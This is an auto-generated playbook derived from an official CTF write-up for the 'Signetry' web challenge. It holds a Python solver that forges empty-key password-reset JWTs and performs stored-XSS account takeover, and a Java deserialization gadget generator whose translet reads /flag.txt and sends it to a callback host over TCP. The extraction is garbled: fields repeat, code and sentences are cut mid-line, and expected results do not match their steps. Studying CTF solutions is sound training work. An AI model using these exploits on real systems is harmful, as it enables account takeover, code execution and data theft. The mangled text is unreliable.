# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-74792D5560B9CD8A`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: web/signetry/official_writeup.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/signetry/official_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Signetry 1st June 2026 Prepared By: dimasma0305 Challenge Author(s): dimasma0305 Difficulty: Hard Classification: Official

## Concept

Signetry 1st June 2026 Prepared By: dimasma0305 Challenge Author(s): dimasma0305 Difficulty: Hard Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Ability to audit Go, Java, and React source.
- Familiarity with JWT signing and password-reset flows.
- Familiarity with Apache mod_negotiation and internal redirects.
- Understanding of authenticated browser-bot exploitation.
- Understanding of client-side sharding in go-redis Ring.
- Familiarity with Java deserialization and gadget chains.

## Tools

python, file

## Phases

### analysis: Stage 1: Maintainer account takeover

Requests to the model routes return 401 without a session. A standard account can browse the catalog but cannot use /stage, /seal, or /withdraw. Crownspire stores random session identifiers on the server, so the player cannot forge a maintainer session directly. The public catalog identifies dms@htb.com as the platform owner, which makes its password-reset flow the next authentication path to inspect. Crownspire uses github.com/qor/auth for password-provider operations. In that dependency, auth.

Documented artifact:
POST /auth/password/update HTTP/1.1
Content-Type: application/x-www-form-urlencoded

reset_password_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJqdGkiOiJkbXNAaHRiLmNvbSJ9.tUUYI_xBWaeAFAlVB8q7SjWKTZbTH9dai2dlYh0W9fU&new_password=Marr_Reset_2026%21

POST /api/login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

login=dms@htb.com&password=<REDACTED_SECRET>

**Expected:** return 401 without a session.

### analysis: Stage 2: Curator account takeover

Calling /finalize with the maintainer session returns 403. The finalization route requires a curator, and the seeded curator is conservator@htb.com; its password is not exposed. The Warden has a separate service role and visits /admin, where MemoryBank.jsx passes each maintainer-controlled appeal body to html-react-parser. The service role cannot call /finalize, but it can reissue a curator credential. The parse() call renders a.body as live DOM. Its replacement hook removes navigation, script,

Documented artifact:
POST /api/attachments?name=trigger.var HTTP/1.1
Authorization: $MAINTAINER_SESSION
Content-Type: text/plain

URI: ../internal/dispatch
Content-Type: text/html

GET /uploads/trigger.var HTTP/1.1

**Expected:** returns 403.

### analysis: Stage 2: Curator account takeover (command 2)

Calling /finalize with the maintainer session returns 403. The finalization route requires a curator, and the seeded curator is conservator@htb.com; its password is not exposed. The Warden has a separate service role and visits /admin, where MemoryBank.jsx passes each maintainer-controlled appeal body to html-react-parser. The service role cannot call /finalize, but it can reissue a curator credential. The parse() call renders a.body as live DOM. Its replacement hook removes navigation, script,

Documented artifact:
@keyframes <REDACTED_FLAG><REDACTED_FLAG>}
z

**Expected:** returns 403.

### analysis: Stage 4: Unsafe model deserialization

With the review markers gone, the player can call /finalize using the curator session. Crownspire authenticates to the loopback /certify route with the per-boot registry token and relays the surviving model. The controller then passes the request body to CertifierService.accept(). 1. DL4JModelValidator.validateMultiLayerNetwork (CertifierService.java:35) checks the archive but ignores the optional preprocessor.bin sidecar. 2. restoreMultiLayerNetwork() (CertifierService.java:58) deserializes tha

```java
byte[] prep = zipFile.get(PREPROCESSOR_BIN);
if (prep != null) {
    InputStream stream = new ByteArrayInputStream(prep);
    ObjectInputStream ois = new ObjectInputStream(stream);

    try {
        preProcessor = (DataSetPreProcessor) ois.readObject();
    } catch (ClassNotFoundException e) {
        throw new RuntimeException(e);
    }

    gotPreProcessor = true;
}
```

### exploitation: Exploitation

local.poc.SignetryPayload builds the poisoned preprocessor.bin with classes already present in the registry. Its translet reads /flag.txt and connects to the callback address stored in a fixed-length placeholder. The solver patches that address before staging the model. The registry exposes /files only on its loopback service, so the exploit returns the flag through the outbound connection. The complete payload generator follows:

```java
package local.poc;

import javassist.*;
import org.deeplearning4j.nn.conf.MultiLayerConfiguration;
import org.deeplearning4j.nn.conf.NeuralNetConfiguration;
import org.deeplearning4j.nn.conf.layers.OutputLayer;
import org.deeplearning4j.nn.multilayer.MultiLayerNetwork;
import org.deeplearning4j.util.ModelSerializer;
import org.nd4j.linalg.activations.Activation;
import org.nd4j.linalg.lossfunctions.LossFunctions;

import java.io.*;
import java.lang.reflect.Field;
import java.nio.file.*;
import java.util.*;
import java.util.zip.*;

/**
 * Builds a DL4J model ZIP with a serialized gadget in `preprocessor.bin`.
 *
 * DL4JModelValidator ignores the sidecar. ModelSerializer later reads it through
 * ObjectInputStream. PriorityQueue invokes shaded Guava's UsingToStringOrdering,
 * which calls POJONode.toString(). Shaded Jackson then reaches
 * TemplatesImpl.newTransformer() and initializes the translet.
 *
 * Javassist removes BaseJsonNode.writeReplace() before Jackson loads so POJONode
 * serializes directly. Javassist is required only while building the payload.
 *
 * The target is DL4J 1.0.0-M2.1 on Java 11. The serialized graph contains shaded
 * Guava, shaded Jackson, and JDK classes available in the registry.
 *
 * Args:
 *   [0] output model zip   (default: model-rce.zip)
 *   [1] flag source path   (default: /flag.txt)
 *   [2] standalone blob out (default: .preprocessor.bin): the raw serialized
 *       sidecar retained for inspection and gadget testing.
 *
 * The translet exfiltrates the flag over a TCP socket to a 48-byte host:port
 * placeholder (EXFIL_PLACEHOLDER) that the official solver overwrites in-place
 * (same length) at solve time, so retargeting needs no Java toolchain.
 */
public class SignetryPayload {

    public static void main(String[] args) throws Exception {
        String modelPath = args.length > 0 ? args[0] : "model-rce.zip";
        String flagSrc   = args.length > 1 ? args[1] : "/flag.txt";
        String blobPath  = args.length > 2 ? args[2] : modelPath + ".preprocessor.bin";

        Path modelFile = Path.of(modelPath).toAbsolutePath();
        Files.createDirectories(modelFile.getParent());
        Files.deleteIfExists(modelFile);

        System.out.println("[payload] flag=" + flagSrc + " -> exfil placeholder=" + EXFIL_PLACEHOLDER);

        // Strip BaseJsonNode.writeReplace() before any Jackson class loads.
        System.out.println("[payload] patching shaded BaseJsonNode (remove writeReplace)...");
        removeWriteReplace();

        // Build TemplatesImpl with the translet bytecode.
        System.out.println("[payload] building TemplatesImpl translet...");
        Object templates = createTemplatesImpl(flagSrc);

        // Wrap TemplatesImpl in the shaded POJONode after applying the patch.
        Object pojoNode = Class.forName("org.nd4j.shade.jackson.databind.node.POJONode")
                .getDeclaredConstructor(Object.class).newInstance(templates);

        // Use the shaded Guava ordering as the PriorityQueue comparator.
        Class utoClass = Class.forName("org.nd4j.shade.guava.collect.UsingToStringOrdering");
        Field instanceField = utoClass.getDeclaredField("INSTANCE");
        instanceField.setAccessible(true);
        @SuppressWarnings("unchecked")
        Comparator toStringOrdering = (Comparator) instanceField.get(null);

        PriorityQueue queue = new PriorityQueue<>(2, toStringOrdering);
        queue.add("dummy1");
        queue.add("dummy2");
        // Replace the heap entries after add() to avoid triggering the gadget here.
        Field queueField = PriorityQueue.class.getDeclaredField("queue");
        queueField.setAccessible(true);
        Object[] queueArr = (Object[]) queueField.get(queue);
        queueArr[0] = pojoNode;
        queueArr[1] = pojoNode;

        System.out.println("[payload] serializing PriorityQueue/UsingToStringOrdering/POJONode chain...");
        byte[] payload = serialize(queue);
        System.out.println("[payload] payload size=" + payload.length);

        // Write the standalone gadget blob for inspection and sidecar tests.
        Path blobFile = Path.of(blobPath).toAbsolutePath();
        Files.createDirectories(blobFile.getParent());
        Files.write(blobFile, payload);
        System.out.println("[payload] wrote blob " + blobFile);

        // Write the complete poisoned model used by the solver and local gadget test.
        writeBenignModel(modelFile);
        injectPreprocessorSidecar(modelFile, payload);

        System.out.println("[payload] wrote " + modelFile);
        System.out.println("[payload] done");
    }

    /**
     * Remove writeReplace() from the shaded BaseJsonNode so POJONode serializes
     * directly. This must run before any Jackson class loads.
     */
    private static void removeWriteReplace() throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass ct = pool.get("org.nd4j.shade.jackson.databind.node.BaseJsonN
```

**Expected:** returns the flag through the outbound connection.

### analysis: Connecting to the server

The player supplies a callback address that the registry can reach. The solver opens the listener before sending the first request. A favorable Redis placement occurs in approximately one quarter of attempts, so the solver repeats stage, withdraw, and finalize until /finalize returns 202. htb/solver.py (full solver)

```python
#!/usr/bin/env python3
"""
Signetry: official solver.

Front service: Crownspire (Go + gin + go-redis Ring), the only public service.
Back service:  Signetry registry (DL4J, internal): the deserialization sink + flag.

The solve() function implements four stages.

Stage 1 takes over the maintainer account. Crownspire stores opaque login sessions on
the server, but POST /auth/password/update validates reset tokens through qor/auth's
default SessionStorer. The application never sets its signing secret, so an HS256 token
signed with an empty HMAC key can reset the published maintainer account.

Stage 2 obtains a curator session. The maintainer submits stored XSS in an appeal and
uses an Apache mod_negotiation type map to reach the loopback-only
/internal/dispatch endpoint. The Warden opens the appeal with a service session.
Because its cookie is HttpOnly, the payload uses a same-origin request to reset the
conservator's password.

Stage 3 bypasses model review. /withdraw sends DEL(unsealed, intake, blob) through a
go-redis Ring. The Ring selects a shard from the first key, so a blob on the other shard
survives after both review markers are removed. This placement occurs in about one
quarter of attempts.

Stage 4 triggers unsafe DL4J deserialization. ModelSerializer restores the poisoned
preprocessor.bin with a raw ObjectInputStream. The gadget reads /flag.txt and sends it
to the callback listener because the registry's /files endpoint is not exposed at the
Apache edge.

The solver uses only the Python standard library and retries the Redis stage until
finalization succeeds.
"""

import argparse
import base64
import hashlib
import hmac
import io
import json
import os
import re
import socket
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile

DEFAULT_MODEL = os.path.join(os.path.dirname(os.path.abspath(__file__)), "poisoned-model.zip")

# Fixed-length (48-byte) callback placeholder baked into the gadget translet. The solver
# overwrites these exact bytes in the model's preprocessor.bin with the real host:port
# (padded back to 48 bytes), so the translet connects to the configured listener. Keep in sync
# with SignetryPayload.EXFIL_PLACEHOLDER.
EXFIL_PLACEHOLDER = b"@@SIGEXFIL@@127.0.0.1:09001@@@@@@@@@@@@@@@@@@@@@"

# The maintainer account appears in GET /api/models. Its generated password is
# unknown, so the reset flaw assigns a known password.
MAINTAINER = "dms@htb.com"
NEW_PASSWORD = "Marr_Reset_2026!"

# /finalize requires the curator role. The Warden's service session resets this
# account through stored XSS, after which the solver logs in with the new password.
CONSERVATOR = "conservator@htb.com"
CURATOR_PW = "Review_Reset_2026!"

# The appeal parser blocks navigation and executable elements but preserves event
# attributes on custom elements. A CSS animation triggers onanimationstart after
# the async render. The handler performs the credential reset in the same origin.
MXSS_PAYLOAD = (
    '@keyframes <REDACTED_FLAG><REDACTED_FLAG>}'
    'z'
)

def _b64u(b: bytes) -> bytes:
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge_reset_token(uid: str) -> str:
    """Forge a qor/auth password-reset token signed with an empty HMAC key.

    qor/auth's SessionStorer leaves SignedString unset, so ValidateClaims verifies
    HS256 against []byte(""). The reset handler trusts claims.Id (the JWT `jti`) as
    the target account, so the token uses the supplied uid.
    """
    header = _b64u(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = _b64u(json.dumps({"jti": uid}, separators=(",", ":")).encode())
    signing_input = header + b"." + payload
    sig = _b64u(hmac.new(b"", signing_input, hashlib.sha256).digest())  # key = ""
    return (signing_input + b"." + sig).decode()

def http(method, url, data=None, ctype="application/json", extra=None, timeout=15):
    headers = {}
    if data is not None:
        headers["Content-Type"] = ctype
    if extra:
        headers.update(extra)
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def form(fields):
    return urllib.parse.urlencode(fields).encode(), "application/x-www-form-urlencoded"

def takeover(gw):
    """Reset the maintainer password and return an authenticated session header."""
    print(f"[*] forging a qor/auth reset token for {MAINTAINER} (empty signing secret)")
    body, ctype = form({"reset_password_token": forge_reset
```

**Expected:** returns 202.

### flag_recovery: Getting the flag

Running the validated solver starts the callback listener and executes all four stages. The final local test completed on the first Redis placement attempt:

```bash
python3 htb/solver.py --host localhost --port 4000 --lhost {target_ip} --lport 9001
[*] gadget will exfil /flag.txt to {target_ip}:9001
[*] forging a qor/auth reset token for dms@htb.com (empty signing secret)
[*] logging in with the new password
[+] session established, whoami: {"role":"maintainer","sub":"dms@htb.com"}
[*] submitting stored XSS appeal (custom-element onanimationstart)
[*] uploading type map and dispatching the Warden through an internal redirect
[*] waiting 10s for the Warden to triage the queue
[+] curator session established, whoami: {"role":"curator","sub":"conservator@htb.com"}
[*] exploiting go-redis Ring cross-shard DEL (retry until keys shard apart)
[+] attempt 1: shard split hit, model relayed to /certify
[*] waiting for the gadget to call back with the flag...

[+] Flag: <REDACTED_FLAG>
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `web/signetry/official_writeup.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/web/signetry/official_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
